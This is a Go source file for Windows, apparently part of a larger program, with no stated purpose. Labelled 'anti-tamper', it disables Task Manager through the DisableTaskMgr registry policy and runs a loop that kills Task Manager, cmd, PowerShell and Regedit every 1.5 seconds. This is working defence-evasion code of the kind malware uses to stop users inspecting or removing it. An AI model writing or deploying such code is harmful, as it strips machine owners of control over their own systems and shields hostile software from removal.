package main

import (
	"context"
	"strings"
	"sync/atomic"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"
	"golang.org/x/sys/windows/registry"
)

var antiTamperEnabled atomic.Bool

var blockedProcesses = map[string]bool{
	"taskmgr.exe":    true,
	"cmd.exe":        true,
	"powershell.exe": true,
	"pwsh.exe":       true,
	"regedit.exe":    true,
}

func SetAntiTamper(enabled bool) {
	antiTamperEnabled.Store(enabled)
	setDisableTaskMgrRegistry(enabled)
}

func setDisableTaskMgrRegistry(disable bool) {
	val := uint32(0)
	if disable {
		val = 1
	}
	key, _, err := registry.CreateKey(
		registry.LOCAL_MACHINE,
		`SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`,
		registry.SET_VALUE,
	)
	if err == nil {
		_ = key.SetDWordValue("DisableTaskMgr", val)
		_ = key.Close()
	}
}

func StartProcessBlocker(ctx context.Context) {
	ticker := time.NewTicker(1500 * time.Millisecond)
	defer ticker.Stop()

	for {
		select {
		case <-ctx.Done():
			return
		case <-ticker.C:
			if antiTamperEnabled.Load() {
				killBlockedProcesses()
			}
		}
	}
}

func killBlockedProcesses() {
	snap, err := windows.CreateToolhelp32Snapshot(windows.TH32CS_SNAPPROCESS, 0)
	if err != nil {
		return
	}
	defer windows.CloseHandle(snap)

	var entry windows.ProcessEntry32
	entry.Size = uint32(unsafe.Sizeof(entry))

	if err := windows.Process32First(snap, &entry); err != nil {
		return
	}

	for {
		exeName := strings.ToLower(windows.UTF16ToString(entry.ExeFile[:]))
		if blockedProcesses[exeName] {
			hProc, err := windows.OpenProcess(windows.PROCESS_TERMINATE, false, entry.ProcessID)
			if err == nil {
				_ = windows.TerminateProcess(hProc, 1)
				_ = windows.CloseHandle(hProc)
			}
		}
		if err := windows.Process32Next(snap, &entry); err != nil {
			break
		}
	}
}
